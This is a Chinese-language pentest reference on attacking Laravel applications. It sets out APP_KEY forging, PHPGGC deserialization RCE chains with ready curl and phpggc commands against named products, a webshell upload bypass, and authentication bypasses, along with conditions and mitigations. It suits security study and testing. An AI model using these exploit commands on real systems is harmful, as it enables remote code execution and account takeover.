---
attack_surface:
  - 编码/序列化滥用
  - 配置缺陷
  - 认证/授权绕过
impact:
  - 远程代码执行
  - 身份伪造
  - 信息泄露
risk_level: 严重
prerequisites:
  - Laravel 框架基础（Encrypter、中间件、验证器）
  - PHP 序列化与魔术方法（__wakeup、__destruct）
  - 反序列化 gadget 链与 PHPGGC 基本概念
related_techniques:
  - php-deserialization
  - sqli
  - xss
  - auth-bypass
  - file-upload-validation-bypass
difficulty: 高级
tools:
  - phpggc
  - laravel-crypto-killer
  - metasploit
  - nuclei
  - burp-suite
---

# Laravel — Laravel Framework Attack Surface — Laravel 框架攻击面

> 关联文档：[反序列化](../../User%20input/Structured%20objects/Deserialization/README.md) · [Mass Assignment](../../Other%20Helpful%20Vulnerabilities/Mass%20Assignment/README.md) · [文件上传](../../Files/File%20Upload/README.md) · [XSS](../../User%20input/Reflected%20Values/XSS/README.md) · [SQL 注入](../../User%20input/Search/SQL%20Injection/README.md)

---

### 知识路径

```text
Laravel 安全（本文档）
  ├── 前置知识：Laravel Encrypter — AES-256-CBC/GCM、HMAC、serialize/unserialize
  ├── 前置知识：PHP 反序列化 — __wakeup、__destruct 与 gadget 链
  ├── 进阶：APP_KEY 获取/爆破 → 加密序列化对象 → decrypt() sink RCE
  │   └── 工具：phpggc、laravel-crypto-killer
  ├── 进阶：HTTP argv/env override（CVE-2024-52301）→ 环境闸门认证绕过
  ├── 进阶：files.* 通配符校验绕过（CVE-2025-27515）→ 上传 webshell
  ├── 关联：Deserialization — PHPGGC 与 Laravel Livewire hydration
  │   └── 参见：User input/Structured objects/Deserialization
  ├── 关联：Mass Assignment — Eloquent 批量赋值与 lomkit 规则覆盖
  │   └── 参见：Other Helpful Vulnerabilities/Mass Assignment
  ├── 关联：File Upload — 上传原语与 webshell
  │   └── 参见：Files/File Upload
  └── 关联：XSS — Laravel 调试错误页反射 XSS
      └── 参见：User input/Reflected Values/XSS
```

---

# 0x01 原理与分类

## 1.0 TL;DR

Laravel 是基于 PHP 的全栈 Web 框架，安全核心围绕 32 字节 `APP_KEY`、`Illuminate\Encryption\Encrypter` 的 AES-256-CBC/GCM 加密，以及 `serialize()`/`unserialize()` 语义展开。典型攻击链是：获取或爆破 `APP_KEY` → 用 PHPGGC 生成 gadget 链并经 `Crypt::encrypt()` 或 laravel-crypto-killer 重新加密 → 投递到应用的 `decrypt()` sink（路由参数、Cookie、session）触发反序列化 RCE；另有 `register_argc_argv` 驱动的 `--env` 覆盖认证绕过、`files.*` 通配符校验绕过、token guard 非字符串凭据绕过与 Laravel 调试错误页反射 XSS。本文名词：`APP_KEY` 是 Encrypter 的主密钥；MAC 是密文完整性校验值；GCM tag 是 AEAD 模式下的认证标签；PHPGGC gadget 链是 PHP 反序列化利用链；Ignition 是 Laravel 调试工具；Laravel 11 的 debug 错误页由内置异常渲染器（Illuminate\Foundation\Exceptions\Renderer）生成；`register_argc_argv` 控制 PHP 是否把查询串解析为 `argv`。

## 1.1 攻击面

| 攻击面 | Laravel 组件 | 典型技术 | 章节 |
|--------|--------------|---------|------|
| 编码/序列化滥用 | `Illuminate\Encryption\Encrypter`、各处 `decrypt()` sink | 已知或爆破 `APP_KEY` → 加密序列化对象 → 反序列化 RCE | 3.2、3.3、3.10 |
| 配置缺陷 | `APP_DEBUG`、`.env`、`register_argc_argv`、`/_ignition`/`/_debugbar`/`/telescope`/`/horizon` | 调试页与开发端点信息泄露、按请求切换环境 | 2.1、3.4 |
| 认证/授权绕过 | token guard、签名 URL、`app()->environment()` 闸门 | 非字符串 API 凭据、body 覆盖已签 query、`--env` 覆盖 | 3.4、3.7、3.8 |
| 注入类 | 查询构造器与 Eloquent 中的不安全 SQL 函数；lomkit filter | SQL 注入（外链指针）、未过滤 filter | 3.1、3.6.2 |
| 文件上传 | Validator 的 `files.*`/`images.*` 通配符规则 | 校验完全跳过 → 文件落盘 → webshell | 3.5 |
| 客户端利用 | Laravel 调试错误页 | 反射 XSS、会话令牌窃取 | 3.9 |

## 1.2 分类依据

按信任边界归类，而不是按 CVE 时间线：

1. **密钥边界**：`APP_KEY` 同时承担加密与完整性密钥，泄露或弱密钥会把“可读的 Cookie”变成“可伪造的序列化对象”。
2. **请求解析边界**：PHP 的 `register_argc_argv`、Laravel 的 request input 优先级、token guard 的类型处理、Validator 的通配符展开，会让攻击者以与开发者预期不同的方式解释同一请求。
3. **调试/运维边界**：`APP_DEBUG`、Ignition、Debugbar、Telescope、Horizon 与 `.env` 把开发期能力暴露到生产环境。

0x0A 的检测与加固建议由上述机制推导，不引入新的版本、CVE 或 gadget 链结论。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

确认目标是 Laravel 只是起点；真正决定攻击路径的是密钥、调试开关与中间件配置。

### 2.1.1 指纹与暴露的开发端点

用于识别 Laravel 栈与生产环境中危险开发工具的快速检查：

- `/_ignition/health-check` → Ignition 存在（CVE-2021-3129 使用的调试工具）。若无需认证即可访问，应用可能处于 debug 或配置错误状态。
- `/_debugbar` → Laravel Debugbar 资源；通常表明 debug 模式。
- `/telescope` → Laravel Telescope（开发监控）。若公开，预期存在广泛信息泄露与可能的操作入口。
- `/horizon` → 队列仪表盘；泄露版本，有时包含受 CSRF 保护的操作。
- `X-Powered-By`、Cookie `XSRF-TOKEN` 与 `laravel_session`、Blade 错误页也有助于指纹识别。

```bash
# Nuclei quick probe
nuclei -u https://target -tags laravel -rl 30
# Manual spot checks
for p in _ignition/health-check _debugbar telescope horizon; do curl -sk https://target/$p | head -n1; done
```

`-nt` 是 `-new-templates`（只跑最新新增模板），常规指纹不要加；`-tags laravel` 才是按标签选模板。端点是否命中应结合状态码、页面标题与响应体判断，不能只看首行。

### 2.1.2 调试模式与泄露面

Laravel 处于 debug 模式时，错误页可能暴露源码、配置与敏感数据。例如 `http://127.0.0.1:8000/profiles` 这类页面。该状态通常也是利用其他 Laravel RCE CVE 的前提。调试错误页还可能披露环境变量值（见 2.1.3）；调试错误页的反射 XSS 见 3.9。

### 2.1.3 .env 泄露

Laravel 部署常把加密用的 `APP_KEY` 与其他凭据存放在 `.env`。路径穿越或文件泄露漏洞可能通过类似 `/../.env` 的路径暴露该文件；启用的调试错误页也可能披露环境值。拿到 `APP_KEY` 后，可解密并重新加密 Cookie（见 3.2、A.3.3）。

### 2.1.4 公网密文与 APP_KEY 大规模发现

默认 Laravel 安装、非重定向响应通常设置 `XSRF-TOKEN` 与 `laravel_session` 两个加密 Cookie，因此公网扫描器（Shodan、Censys 等）会泄露数百万份可离线攻击的密文 [Laravel: APP_KEY leakage analysis（EN）— Synacktiv](https://www.synacktiv.com/en/publications/laravel-appkey-leakage-analysis)。

Synacktiv 2024–2025 年公布的研究数据（[英文版](https://www.synacktiv.com/en/publications/laravel-appkey-leakage-analysis)、[法语版](https://www.synacktiv.com/publications/laravel-analyse-de-fuite-dappkey.html)）：

- 2024 年 7 月数据集：580,461 个 cipher，23,149 个 key 被破解（3.99%）。
- 2025 年 5 月数据集：625,059 个 cipher，22,212 个 key 被破解（3.56%）。
- 2024-07 有 1326 台、2025-05 有 1091 台仍可利用 CVE-2018-15133；判定依据是部分 XSRF-TOKEN 的明文以 `s:` 开头（PHP 序列化数据）。
- 存在大量 key 复用：Top-10 `APP_KEY` 是商业 Laravel 模板（UltimatePOS、Invoice Ninja、XPanel 等）内置的默认值。
- 私有 Go 工具 **nounours** 将 AES-CBC/GCM 爆破吞吐推到约 15 亿次/秒，全数据集破解可在两分钟内完成。

`nounours` 不可公开获取；公开工具中可用 laravel-crypto-killer 的 bruteforce 模式，但其吞吐远低于 nounours（见 A.3.2）。统计口径与数据来源见 Synacktiv 研究 [Laravel: APP_KEY leakage analysis（EN）— Synacktiv](https://www.synacktiv.com/en/publications/laravel-appkey-leakage-analysis)。

### 2.1.5 定位 files.* 校验模式

- 静态检查：`rg -n "files\\.\*" -g"*.php" app/`，或检查 `FormRequest` 类中 `rules()` 返回的数组是否包含 `files.*`。
- 动态检查：在预生产环境通过 Xdebug 或 Laravel Telescope 钩住 `Illuminate\Validation\Validator::validate()`，记录命中漏洞规则的每个请求。
- 中间件/路由审查：一次处理多个文件的上传端点（头像导入、文档门户、拖拽组件）往往信任 `files.*`。

静态搜索只匹配字面量，变量拼接出的规则可能漏报；Telescope 需开启且可访问。具体查询式与字段示例需按应用调整。

## 2.2 前置条件与限制

| 技术 | 前置条件 | 失败/限制 |
|------|---------|-----------|
| APP_KEY 伪造（3.2、3.3） | 已知 32 字节 `APP_KEY`；存在可达的 `decrypt()` sink；目标已加载的类中存在可用 gadget 链 | `Crypt::encrypt($chain)` 默认二次序列化；目标必须对攻击者数据执行 `unserialize()`；MAC/tag 必须用同一 `APP_KEY` 重算 |
| 大规模 APP_KEY 爆破（2.1.4） | 捕获加密 Cookie；`APP_KEY` 为模板默认值或低熵 | 强随机 key 不可爆破；需要离线算力 |
| CVE-2024-52301（3.4） | PHP `register_argc_argv=On`；Laravel <6.20.45、7.0.0–7.30.6、8.0.0–8.83.27、9.0.0–9.52.16、10.0.0–10.48.22、11.0.0–11.30.x；应用有环境相关分支 | 仅按请求生效、无持久化；判断覆盖是否生效应看环境相关输出是否变化（页脚版本、调试横幅、详细错误），字符串被回显本身不能证明覆盖生效 |
| CVE-2025-27515（3.5） | Laravel 10.0.0–10.48.28、11.0.0–11.44.0、12.0.0–12.1.0（GHSA 记 <11.44.1，涵盖更早分支）；规则挂在 `files.*`/`images.*`；构造 multipart 键名；落盘目录 Web 可访问 | 修复版本 10.48.29/11.44.1/12.1.1 会拒绝构造的属性名；非通配符规则不受影响；控制器层额外校验会拦截 |
| CVE-2025-47275（3.6.1） | `auth0/laravel-auth0 <= 7.16.0` 使用默认 CookieStore；`auth0/auth0-php >= 8.0.0-BETA1` 且 `< 8.14.0`；`.env` 中 `AUTH0_SESSION_STORAGE=cookie` | 修复提交要求 GCM tag 必须为 16 字节（`VAL_CRYPTO_TAG_LENGTH_BYTES = 16`），此前代码未校验 tag 长度；公告未给爆破成本/算力估计 |
| CVE-2025-48490（3.6.2） | `lomkit/laravel-rest-api < 2.13.0`；应用使用按 action 合并的规则 | 需要具体 action 的可覆盖规则；GitLab 公告只称未授权数据可能被接受或处理，未确认 mass assignment 或 SQL 注入；是否构成取决于应用如何使用被覆盖的规则 |
| Token guard（3.7） | `driver => token`、`hash => false`、明文 `api_token` 列（MySQL/MariaDB）；路由接受 POST | 不适用于 Sanctum/Passport；查询串 `api_token[]=0` 不等价；公开路由的 `200` 不足以证明 |
| 签名 URL（3.8） | 有效签名链接；控制器用 `input()`/`all()`/动态属性读取已签字段；栈允许 GET 携带 body | 控制器改读 `query()` 或签名被拒绝即为阴性；GET body 可行性依赖服务器/SAPI：Laravel 侧 `input()` 会读 JSON body，但 Nginx/Apache/PHP-FPM 是否转发 GET body 需实测 |
| CVE-2024-13918/13919（3.9） | Laravel 11.9.0–11.35.1；`APP_DEBUG=true`；未捕获异常由 Laravel 内置异常渲染器（debug 模式）渲染 | CVE-2024-13918 回显请求参数/请求体，CVE-2024-13919 回显路由参数；修复版本 11.36.0 |
| CVE-2018-15133（3.10） | 受影响 Laravel 版本；已知或可爆破的 `APP_KEY`；Cookie 解密/反序列化路径可达 | 受影响：Laravel ≤5.5.41 与 5.6.0–5.6.29（MITRE 原文为 `through 5.5.40 and 5.6.x through 5.6.29`；5.5.41 仍不含修复提交）；修复：5.5.42、5.6.30 |
| CVE-2021-3129（3.11） | 可达应用；存在漏洞的 `facade/ignition`；debug 功能开启 | 仅安装 Laravel 或仅监听 loopback 不够；本地服务需确认低权限账户可达 HTTP 且 PHP 进程以高权限身份运行 |

---

# 0x03 具体技术

## 3.1 Laravel SQL 注入

Laravel 查询构造器把用户输入直接用于列名/`addSelect`（尤其是 JSON 列 `->` 语法）时会导致 SQL 注入；[Unsafe SQL functions in Laravel — stitcher.io](https://stitcher.io/blog/unsafe-sql-functions-in-laravel) 给出 `addSelect('title->en')` 的注入示例并指出 5.8.11 修复，**不是**完整的不安全函数清单。

## 3.2 APP_KEY 与 Encrypter 内部结构

### 3.2.1 机制

Laravel 在 `Illuminate\Encryption\Encrypter` 下使用 AES-256-CBC（或 GCM）并配合 HMAC 完整性校验。最终发送给客户端的原始密文是 **Base64 编码的 JSON 对象**：

```json
{
  "iv"   : "Base64(random 16-byte IV)",
  "value": "Base64(ciphertext)",
  "mac"  : "HMAC_SHA256(iv||value, APP_KEY)",
  "tag"  : ""                 // only used for AEAD ciphers (GCM)
}
```

`encrypt($value, $serialize=true)` 默认会 `serialize()` 明文，而 `decrypt($payload, $unserialize=true)` 会**自动 `unserialize()`** 解密后的值。因此，任何知道 32 字节密钥 `APP_KEY` 的攻击者都能构造加密的 PHP 序列化对象，并通过魔术方法（`__wakeup`、`__destruct` 等）获得 RCE [Laravel: APP_KEY leakage analysis（EN）— Synacktiv](https://www.synacktiv.com/en/publications/laravel-appkey-leakage-analysis)、[Laravel : analyse de fuite d'APP_KEY（FR）— Synacktiv](https://www.synacktiv.com/publications/laravel-analyse-de-fuite-dappkey.html)。该结构适用于 Laravel ≥5.6。

### 3.2.2 怎么用

最小 PoC（框架 ≥9.x）：

```php
use Illuminate\Support\Facades\Crypt;

$chain = base64_decode('<phpggc-payload>'); // e.g. phpggc Laravel/RCE13 system id -b -f
$evil  = Crypt::encrypt($chain);            // JSON->Base64 cipher ready to paste
```

将生成字符串注入任意存在漏洞的 `decrypt()` sink（路由参数、Cookie、session 等）。

> **注意**：已核实：`Crypt::encrypt($value, $serialize = true)` 默认对明文 `serialize()`；`decrypt($payload, $unserialize = true)` 默认 `unserialize()`。对已经是序列化字符串的 `$chain`，应使用 `Crypt::encrypt($chain, false)`；否则解密端只 `unserialize()` 一次得到字符串而非对象。因此上面的片段不能直接当作必定成功的脚本。

### 3.2.3 条件与失败场景

- 必须获得 32 字节 `APP_KEY`：泄露（`.env`、调试页、备份文件）或弱密钥爆破。
- 目标必须存在把攻击者可控数据送入 `decrypt()` 的 sink，且 `decrypt()` 保持默认 `$unserialize=true`。
- 目标已加载的代码中必须存在可用 gadget 链；PHPGGC 提供 `Laravel/RCE9`、`Laravel/RCE13`、`Laravel/RCE15` 等链（见 [反序列化](../../User%20input/Structured%20objects/Deserialization/README.md)）。
- MAC/tag 必须用同一 `APP_KEY` 重算；密钥错误或密文被改动会导致解密失败。
- CBC 与 GCM 的密文结构不同：GCM 使用 `tag` 字段做 AEAD 认证；脚本或工具只实现一种模式时，对另一种模式会失败。

## 3.3 真实世界 decrypt() sink 与 gadget 链

### 3.3.1 机制

现已公开的真实 `decrypt()` sink 与对应 gadget 链（[英文版](https://www.synacktiv.com/en/publications/laravel-appkey-leakage-analysis)、[法语版](https://www.synacktiv.com/publications/laravel-analyse-de-fuite-dappkey.html)）：

| Project | Vulnerable sink | Gadget chain |
|---------|-----------------|--------------|
| Invoice Ninja <5.10.43 (CVE-2024-55555) | `/route/{hash}` → `decrypt($hash)` | Laravel/RCE13 |
| Snipe-IT <7.0.10 (CVE-2024-48987) | `XSRF-TOKEN` cookie when `Passport::withCookieSerialization()` is enabled | Laravel/RCE9 |
| Crater  (CVE-2024-55556) | `SESSION_DRIVER=cookie` → `laravel_session` cookie | Laravel/RCE15 |

精确受影响版本：Invoice Ninja `< 5.10.43`（CVE-2024-55555）；Snipe-IT `< 7.0.10`（CVE-2024-48987）；Crater（CVE-2024-55556）的 CVE 记录未给版本上限。

### 3.3.2 怎么用

利用流程固定为四步：

1. 获取或爆破 32 字节 `APP_KEY`。
2. 用 **PHPGGC** 构造 gadget 链（例如 `Laravel/RCE13`、`Laravel/RCE9` 或 `Laravel/RCE15`）[PHPGGC — PHP Generic Gadget Chains](https://github.com/ambionics/phpggc)。
3. 用 **laravel_crypto_killer.py** 和恢复的 `APP_KEY` 加密序列化后的 gadget。
4. 把密文投递到存在漏洞的 `decrypt()` sink（路由参数、Cookie、session 等）触发 **RCE**。

以下是覆盖上述三个真实 CVE 的命令示例（`tail -n1` 用于去掉工具的状态行；[英文版](https://www.synacktiv.com/en/publications/laravel-appkey-leakage-analysis)、[法语版](https://www.synacktiv.com/publications/laravel-analyse-de-fuite-dappkey.html)）：

```bash
# Invoice Ninja <5.10.43 – /route/{hash}
php8.2 phpggc Laravel/RCE13 system id -b -f > chain.b64
./laravel_crypto_killer.py encrypt -k <APP_KEY> -v "$(tr -d '\n' < chain.b64)" | tail -n1 > cipher.txt
curl "https://victim/route/$(python3 -c 'import urllib.parse;print(urllib.parse.quote(open("cipher.txt").read().strip(),safe=""))')"

# Snipe-IT <7.0.10 – XSRF-TOKEN cookie
php7.4 phpggc Laravel/RCE9 system id -b > chain9.b64
./laravel_crypto_killer.py encrypt -k <APP_KEY> -v "$(tr -d '\n' < chain9.b64)" | tail -n1 > xsrf.txt
curl -H "Cookie: XSRF-TOKEN=$(cat xsrf.txt)" https://victim/login

# Crater – cookie-based session
php8.2 phpggc Laravel/RCE15 system id -b > chain15.b64
./laravel_crypto_killer.py encrypt -k <APP_KEY> -v "$(tr -d '\n' < chain15.b64)" --session_cookie=<orig_hash> | tail -n1 > forged.txt
curl -H "Cookie: laravel_session=<orig>; <cookie_name>=$(cat forged.txt)" https://victim/login
```

密文是 Base64：URL 查询串中的 `+` 必须编码为 `%2B`（否则被当作空格），`/`、`=` 建议一并 percent-encode；Cookie 头中的值不要加引号，含 `;`/空格时需编码。

### 3.3.3 条件与失败场景

- Invoice Ninja 需要 `/route/{hash}` 路由可达；Snipe-IT 仅在开启 `Passport::withCookieSerialization()` 时成立；Crater 需要 `SESSION_DRIVER=cookie`。
- `APP_KEY` 的获取方式因项目而异，本节未给出。
- 成功判据是命令执行结果（如 `id` 回显或带外回调），不是单看 HTTP 200。
- 目标若使用 GCM，工具必须能重算 `tag`；只支持 CBC 的脚本会失败。

## 3.4 CVE-2024-52301 — HTTP argv/env override → 认证绕过

### 3.4.1 机制

当 PHP 的 `register_argc_argv=On`（许多发行版默认）时，PHP 会为 HTTP 请求提供一个由查询串派生的 `argv` 数组。受影响的 Laravel 版本会解析这些“类 CLI”参数，并在运行时接受 `--env=<value>`。攻击者只需把该参数附加到任意 URL，就能为当前 HTTP 请求切换框架环境 [GHSA-gv7v-rgg6-548h — CVE-2024-52301 公告](https://github.com/advisories/GHSA-gv7v-rgg6-548h)、[CVE-2024-52301 PoC — Nyamort](https://github.com/Nyamort/CVE-2024-52301)（仓库开头写作 CVE-2024-50340，疑为笔误，内容对应 52301）。

### 3.4.2 怎么用

- 快速检查：访问 `https://target/?--env=local` 或任意字符串，观察环境相关变化（调试横幅、页脚、详细错误）。判断覆盖是否生效应看这些环境相关输出是否变化；字符串被回显本身不能证明覆盖生效 [HTB Environment：env override → auth bypass — 0xdf](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)。
- 影响示例（业务逻辑信任特殊环境）：若应用包含 `if (app()->environment('preprod')) { /* bypass auth */ }` 这类分支，可把登录 POST 发到 `POST /login?--env=preprod`，从而在无有效凭据时通过认证 [HTB Environment：env override → auth bypass — 0xdf](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)。
- 说明：
  - 仅按请求生效，无持久化。
  - 需要 `register_argc_argv=On` 且目标 Laravel 版本会在 HTTP 请求中读取 argv。
  - 该原语可用于在“debug”环境中暴露更详细的错误，或触发受环境门控的代码路径。
- 缓解：
  - 为 PHP-FPM/Apache 禁用 `register_argc_argv`。
  - 升级 Laravel，使其在 HTTP 请求中忽略 argv，并移除生产路由中与 `app()->environment()` 绑定的信任假设。

最小利用流程（Burp）[HTB Environment：env override → auth bypass — 0xdf](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)：

```http
POST /login?--env=preprod HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
...
email=a@b.c&password=whatever&remember=0xdf
```

其中 `remember=0xdf` 是 0xdf 在 HTB Environment 题解里的具体值，不是通用 payload。

### 3.4.3 条件与失败场景

- `register_argc_argv=On`、存在读取 HTTP argv 的受影响 Laravel 版本、应用存在依赖环境判断的鉴权或业务分支，三者缺一不可。
- 环境切换仅作用于当前请求，不会改变后续请求。
- 受影响：`<6.20.45`、`7.0.0–7.30.6`、`8.0.0–8.83.27`、`9.0.0–9.52.16`、`10.0.0–10.48.22`、`11.0.0–11.30.x`；修复：`6.20.45`、`7.30.7`、`8.83.28`、`9.52.17`、`10.48.23`、`11.31.0`。
- 判断覆盖是否生效应看环境相关输出是否变化（页脚版本、调试横幅、详细错误）；字符串被回显本身不能证明覆盖生效。

## 3.5 CVE-2025-27515 — 通配符文件校验绕过（files.*）

### 3.5.1 机制

Laravel **10.0.0–10.48.28、11.0.0–11.44.0** 与 12.0.0–12.1.0 允许构造的 multipart 请求完全跳过挂在 `files.*` / `images.*` 上的任何规则；修复版本为 **10.48.29、11.44.1、12.1.1**（GHSA 只列 11.44.1/12.1.1；10.x 的修复见 10.48.29 的 `Validator.php`）[GHSA-78fx-h6xr-vch4 — Laravel 通配符文件校验绕过（CVE-2025-27515）](https://github.com/laravel/framework/security/advisories/GHSA-78fx-h6xr-vch4)。负责展开通配符键的解析器可能被攻击者控制的占位符（例如预置 `__asterisk__` 段）混淆，于是框架会水合 `UploadedFile` 对象，却从不执行 `image`、`mimes`、`dimensions`、`max` 等规则。恶意文件一旦落入 `Storage::putFile*`，就可转向文件上传原语（webshell、日志投毒、签名 job 反序列化等）。

### 3.5.2 怎么用

实用利用流程：

1. 抓取一次合法上传，在 Burp Repeater 中重放。
2. 复制同一 part，但修改字段名，使其包含占位符 token（例如 `files[0][__asterisk__payload]`），或再嵌套一层数组（`files[0][alt][0]`）。在受影响版本上，第二个 part 从不被校验，却仍成为 `UploadedFile` 条目。
3. 把伪造文件指向 PHP payload（`shell.php`、`.phar`、polyglot），并迫使应用将其存入 Web 可访问磁盘（常见为启用 `php artisan storage:link` 后的 `public/`）。

```bash
curl -sk https://target/upload \
  -F 'files[0]=@ok.png;type=image/png' \
  -F 'files[0][__asterisk__payload]=@shell.php;type=text/plain' \
  -F 'description=lorem'
```

持续 fuzz 键名（`files.__dot__0`、`files[0][0]`、`files[0][uuid]` …），直到找到既能绕过校验器又能写入磁盘的名字；修复版本会立即拒绝这些构造的属性名。源/公告未给完整占位符清单；已见 `__asterisk__`、`__dot__`，其余可按数字/`uuid` 等键名变体 fuzz。

### 3.5.3 条件与失败场景

- 版本落在上述区间（10.0.0–10.48.28、11.0.0–11.44.0，或 12.0.0–12.1.0）。
- 校验规则必须挂在通配符 `files.*` / `images.*` 上；固定字段名或非通配符规则不受影响。
- multipart 字段命名必须进入校验器的通配符展开路径。
- 落盘磁盘必须 Web 可访问；`php artisan storage:link` 是常见条件。
- 控制器层额外校验、磁盘不可写或文件被重命名/移出 Web 根都会中断链。
- 修复版本会拒绝构造的属性名。

## 3.6 生态包漏洞（2025）

以下两个漏洞不在 `laravel/framework` 本体，而在常用生态包；排查时先看 `composer.lock` 与 `.env`。

### 3.6.1 CVE-2025-47275 — Auth0-PHP CookieStore tag 爆破

若项目使用 **Auth0** 登录且采用默认 CookieStore 后端，并且 `auth0/auth0-php` >= **8.0.0-BETA1** 且 < **8.14.0**，则 `auth0` 会话 Cookie 上的 GCM tag 短到可离线爆破。捕获 Cookie 后修改 JSON 载荷（例如设置 `"sub":"auth0|admin"` 与 `app_metadata.roles`），爆破 tag，再重放，即可获得合法的 Laravel guard 会话。快速检查：`composer.lock` 显示 `auth0/auth0-php` >=8.0.0-BETA1 且 <8.14.0，且 `.env` 含 `AUTH0_SESSION_STORAGE=cookie` [CVE-2025-47275 — Auth0-PHP CookieStore tag 爆破（Wiz）](https://www.wiz.io/vulnerability-database/cve/cve-2025-47275)。

修复提交要求 GCM tag 必须为 16 字节（`VAL_CRYPTO_TAG_LENGTH_BYTES = 16`），此前代码未校验 tag 长度；公告未给爆破成本/算力估计。`auth0/laravel-auth0 <= 7.16.0`（修复 7.17.0）；底层 `auth0/auth0-php >= 8.0.0-BETA1` 且 `< 8.14.0`。

### 3.6.2 CVE-2025-48490 — lomkit/laravel-rest-api 校验规则覆盖

`lomkit/laravel-rest-api` 包在 **2.13.0** 之前错误地合并按 action 定义的规则：同一属性上后定义的规则覆盖先定义的规则，使构造的字段跳过校验（例如在 `update` action 中覆盖 `filter` 规则）；GitLab 公告只称未授权数据可能被接受或处理，未确认 mass assignment 或 SQL 注入 [CVE-2025-48490 — lomkit/laravel-rest-api 校验覆盖（GitLab Advisory）](https://advisories.gitlab.com/composer/lomkit/laravel-rest-api/CVE-2025-48490/)。实用检查：

- `composer.lock` 列出 `lomkit/laravel-rest-api` <2.13.0。
- `/_rest/users?filters[0][column]=password&filters[0][operator]==` 被接受而非拒绝，说明 filter 校验被绕过。

该漏洞需要应用实际使用可被覆盖的按 action 规则；是否构成 mass assignment/SQL 注入取决于应用如何使用被覆盖的规则。Eloquent 侧的相关背景见 [Mass Assignment](../../Other%20Helpful%20Vulnerabilities/Mass%20Assignment/README.md)。

## 3.7 Token guard：非字符串 API 凭据

### 3.7.1 机制

该问题即 CVE-2026-114509（GHSA-f9x3-7vq9-cph6）。对于使用 Laravel 内置 `token` guard（`driver => token`，常见为 `auth:api`）且 `hash => false` 的 API 路由，测试 guard 是否接受一个 JSON **数组**来代替 API token。在 `api_token` 列为明文、数据库为 MySQL 或 MariaDB 的受影响部署中，`[0]` 会作为 `whereIn` 的值到达用户提供器；数值强转可匹配一个既有的非数字 token，从而以该用户身份认证请求。本节不描述 Sanctum 或 Passport [GHSA-f9x3-7vq9-cph6 — 非字符串 token guard 认证绕过（CVE-2026-114509）](https://github.com/laravel/framework/security/advisories/GHSA-f9x3-7vq9-cph6)、[CVE-2026-114509 TokenGuard 复现与查询分析 — ArioVeisa](https://github.com/ArioVeisa/cve-2026-114509-laravel-tokenguard)。

### 3.7.2 怎么用

```bash
curl -i 'https://target/api/user' -H 'Accept: application/json' \
  -H 'Content-Type: application/json' -d '{"api_token":[0]}'
```

示例中的 `-d` 会使其成为 POST，因此所选路由必须接受 POST；仅支持 GET 的端点需要改用其允许方法的等价请求 [curl 手册 — `-d` 选项](https://curl.se/docs/manpage.html#-d)。白盒确认时检查 `config/auth.php` 中的 `token` driver 及其 `hash` 设置、用户提供器、数据库引擎与部署的 `laravel/framework` 版本。JSON body 会保留整数数组；查询串 `api_token[]=0` 提供的是字符串元素，与测试载荷不等价 [CVE-2026-114509 TokenGuard 复现与查询分析 — ArioVeisa](https://github.com/ArioVeisa/cve-2026-114509-laravel-tokenguard)。

用无害的已认证读取端点确认，并与缺失或错误字符串 token 的结果对比；若路由本身公开，仅凭 `200` 不足以证明。

### 3.7.3 条件与失败场景

- `hash => false`，且 `api_token` 列以明文存储，数据库为 MySQL 或 MariaDB。
- 路由由内置 `token` guard 保护，而非 Sanctum/Passport。
- 受影响：`10.0.0–10.50.3`、`12.0.0–12.67.x`、`13.0.0–13.28.x`（GHSA 写作 `<13.29.0`、`<12.68.0`、`>=10.0.0,<10.50.4`）；修复：`10.50.4`、`12.68.0`、`13.29.0`。
- 查询串数组形式不等价；公开路由的 `200` 不足以证明。

## 3.8 签名 URL 校验与请求输入优先级

### 3.8.1 机制

Laravel 签名 URL 只认证其路径与查询串，不认证表单或 JSON body。若控制器验证了签名，随后却用 `$request->input()`、`$request->all()` 或动态请求属性读取某个已签值，那么一个**同名**的 body 字段可以覆盖已签的 query 值（[签名路由文档](https://laravel.com/framework/docs/12.x/urls#validating-signed-route-requests)、[请求输入文档](https://laravel.com/framework/docs/12.x/requests#retrieving-input)、[InteractsWithInput.php 源码](https://github.com/laravel/framework/blob/12.x/src/Illuminate/Http/Concerns/InteractsWithInput.php)、[UrlGenerator.php 源码](https://github.com/laravel/framework/blob/12.x/src/Illuminate/Routing/UrlGenerator.php)）。`$request->query()` 只读查询串；`input()` 则会把 body 来源纳入取值优先级。

### 3.8.2 怎么用

获取一个有效签名链接，重放它，并在 body 中为某个 query 值放入无害的替换值，检查动作是否使用了替换值而签名校验仍然成功。该问题同样适用于携带 JSON body 的 `GET` 请求：Laravel 侧成立（`Content-Type: application/json` 时 `Request::getInputSource()` 返回 `json()`，与 HTTP method 无关，`input()` 会优先读 body）；但 GET body 是否被 Nginx/Apache/PHP-FPM 转发取决于部署，需实测。

```http
GET /unsubscribe?email=alice%40example.test&signature=VALID_SIGNATURE HTTP/1.1
Content-Type: application/json

{"email":"bob@example.test"}
```

代码审计时，把已签字段追踪到 `$request->query()`，并检查动作视为可信的 `hasValidSignatureWhileIgnoring()` 参数。

### 3.8.3 条件与失败场景

- 只有控制器用 body 值来选择账户或资源时，才构成授权问题。
- 签名被拒绝，或控制器读取的是已签 query 值，均为阴性结果。
- GET 携带 body 能否到达应用取决于服务器、SAPI 与中间件：Laravel 侧会读 JSON body，但 Nginx/Apache/PHP-FPM 是否转发需实测。
- 其他 Laravel 输入面见 [Mass Assignment](../../Other%20Helpful%20Vulnerabilities/Mass%20Assignment/README.md) 与 [反序列化文档中的 Livewire 一节](../../User%20input/Structured%20objects/Deserialization/README.md)。

## 3.9 CVE-2024-13918 / CVE-2024-13919 — Laravel 调试错误页反射 XSS

### 3.9.1 机制

